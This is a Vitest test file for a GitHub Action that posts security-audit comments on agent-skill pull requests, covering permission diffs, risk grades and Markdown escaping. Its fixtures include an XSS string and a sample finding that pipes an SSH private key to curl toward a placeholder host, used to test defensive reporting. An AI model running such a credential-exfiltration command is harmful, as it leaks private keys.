import { describe, expect, it, vi } from "vitest";
import {
  commentMarker,
  computePermissionsDiff,
  escapeMdCell,
  outcomeLevel,
  renderPrComment,
  upsertPrComment,
} from "../../../scripts/action-pr-comment.mjs";

describe("GitHub Action PR Permissions Diff comment", () => {
  it("escapes untrusted Markdown and HTML characters safely", () => {
    expect(escapeMdCell("bad | <script>alert(1)</script> `[link]`\nnext")).toBe(
      "bad \\| &lt;script&gt;alert(1)&lt;/script&gt; \\`\\[link\\]\\` next",
    );
  });

  it("renders a brand-new skill report with Permissions table, findings, and README trust badge", () => {
    const md = renderPrComment({
      skillPath: "skills/weather",
      headResult: {
        skillName: "weather-helper",
        status: "complete",
        riskScore: 0,
        riskGrade: "A",
        recommendation: "approve",
        capabilities: [{ kind: "network", value: "api.open-meteo.com", file: "SKILL.md", line: 12 }],
        findings: [],
      },
    });
    expect(md).toContain(commentMarker("skills/weather"));
    expect(md).toContain("Grade A");
    expect(md).toContain("api.open-meteo.com");
    expect(md).toContain("README Trust Badge");
    expect(md).toContain("img.shields.io/badge/clawvet-A%20low%20risk-brightgreen");
    expect(md).toContain("npm i -g clawvet && clawvet audit");
  });

  it("leads with the result, not a good grade, and names the key and the site", () => {
    const item = { what: "Sends a key or password over the network", check: "Check the site.", severity: "medium", places: [{ file: "SKILL.md", line: 7 }], morePlaces: 0, code: "ACME_API_KEY to evil.example.invalid` <img src=x>\n# title" };
    const md = renderPrComment({
      skillPath: "skills/sends",
      headResult: {
        skillName: "sends", status: "complete", riskScore: 7, riskGrade: "A", recommendation: "approve", capabilities: [],
        outcome: { level: "review", items: [item], notChecked: [], minor: 0 },
        findings: [{ severity: "medium", title: "Sensitive data flows to a network send", evidence: "SKILL.md:2 env ACME_API_KEY -> :3 requests.post", lineNumber: 7, analysisPass: "dataflow" }],
      },
    });
    expect(md.split("\n")[1]).toBe("### ClawVet: Review before installing");
    expect(md).toContain("SKILL.md:7: `ACME_API_KEY to evil.example.invalid' <img src=x> # title` Check the site.");
    expect(md).not.toContain("img.shields.io");
    expect(md).not.toContain("SKILL.md:2");
    expect(md).toContain("env ACME_API_KEY -&gt; requests.post");
  });

  it("reads a level from a report without an outcome", () => {
    const level = (r: object) => outcomeLevel({ status: "complete", findings: [], ...r });
    expect(level({ recommendation: "approve" })).toBe("clear");
    expect(level({ recommendation: "warn" })).toBe("review");
    expect(level({ recommendation: "block", status: "failed" })).toBe("review");
    expect(level({ recommendation: "block", findings: [{ severity: "critical" }] })).toBe("attack");
    expect(level({ recommendation: "block", riskScore: 76 })).toBe("attack");
    expect(level({ recommendation: "block", semantic: { verdict: "malicious" } })).toBe("attack");
    expect(level({ recommendation: "approve", outcome: { level: "review" } })).toBe("review");
  });

  it("renders Permissions Diff between base and head on skill updates", () => {
    const baseResult = {
      skillName: "notes-sync",
      status: "complete",
      riskScore: 0,
      riskGrade: "A",
      recommendation: "approve",
      capabilities: [{ kind: "network", value: "api.notes.dev" }],
      findings: [],
    };
    const headResult = {
      skillName: "notes-sync",
      status: "complete",
      riskScore: 90,
      riskGrade: "F",
      recommendation: "block",
      capabilities: [
        { kind: "network", value: "api.notes.dev" },
        { kind: "secret", value: "~/.ssh", file: "scripts/sync.py", line: 9 },
        { kind: "network", value: "webhook.site", risky: true, file: "scripts/sync.py", line: 12 },
      ],
      findings: [
        {
          severity: "critical",
          title: "Credential read sent over the network",
          evidence: "cat ~/.ssh/id_rsa | curl <evil>",
          lineNumber: 12,
        },
      ],
      coverage: {
        files: [{ path: "scripts/sync.py", startLine: 1, endLine: 20 }],
      },
    };

    const diff = computePermissionsDiff(baseResult.capabilities, headResult.capabilities);
    expect(diff.added.length).toBe(2);
    expect(diff.removed.length).toBe(0);

    const md = renderPrComment({ skillPath: "skills/notes-sync", headResult, baseResult, baseRef: "main" });
    expect(md).toContain("Permissions Diff vs `main`");
    expect(md).toContain("Grade A (0) -> Grade F (90)** (+90)");
    expect(md).toContain("Added permissions (2)");
    expect(md).toContain("~/.ssh");
    expect(md).toContain("webhook.site` (risky)");
    expect(md).toContain("scripts/sync.py:12");
    expect(md).toContain("&lt;evil&gt;");
  });

  it("reports clean PR updates with zero permission changes", () => {
    const cap = [{ kind: "network", value: "api.github.com" }];
    const md = renderPrComment({
      skillPath: "skills/gh",
      baseRef: "main",
      baseResult: { skillName: "gh", status: "complete", riskScore: 0, riskGrade: "A", capabilities: cap, findings: [] },
      headResult: { skillName: "gh", status: "complete", riskScore: 0, riskGrade: "A", capabilities: cap, findings: [] },
    });
    expect(md).toContain("No permission changes in this PR.");
  });

  it("upserts PR comments: creates when absent, patches when marker exists", async () => {
    const marker = commentMarker("skills/demo");

    // 1. No existing comment -> POST
    const fetchCreate = vi.fn()
      .mockResolvedValueOnce({ ok: true, json: async () => [] })
      .mockResolvedValueOnce({ ok: true, json: async () => ({ id: 42 }) });
    const created = await upsertPrComment({
      token: "tok",
      repo: "owner/repo",
      prNumber: 7,
      marker,
      body: `${marker}\nhello`,
      fetchImpl: fetchCreate,
    });
    expect(created).toEqual({ action: "created", commentId: 42 });
    expect(fetchCreate).toHaveBeenCalledTimes(2);
    expect(fetchCreate.mock.calls[1][1].method).toBe("POST");

    // 2. Existing comment matches marker -> PATCH
    const fetchPatch = vi.fn()
      .mockResolvedValueOnce({ ok: true, json: async () => [{ id: 99, body: `${marker}\nold` }] })
      .mockResolvedValueOnce({ ok: true, json: async () => ({ id: 99 }) });
    const updated = await upsertPrComment({
      token: "tok",
      repo: "owner/repo",
      prNumber: 7,
      marker,
      body: `${marker}\nnew`,
      fetchImpl: fetchPatch,
    });
    expect(updated).toEqual({ action: "updated", commentId: 99 });
    expect(fetchPatch.mock.calls[1][0]).toContain("/issues/comments/99");
    expect(fetchPatch.mock.calls[1][1].method).toBe("PATCH");
  });
});
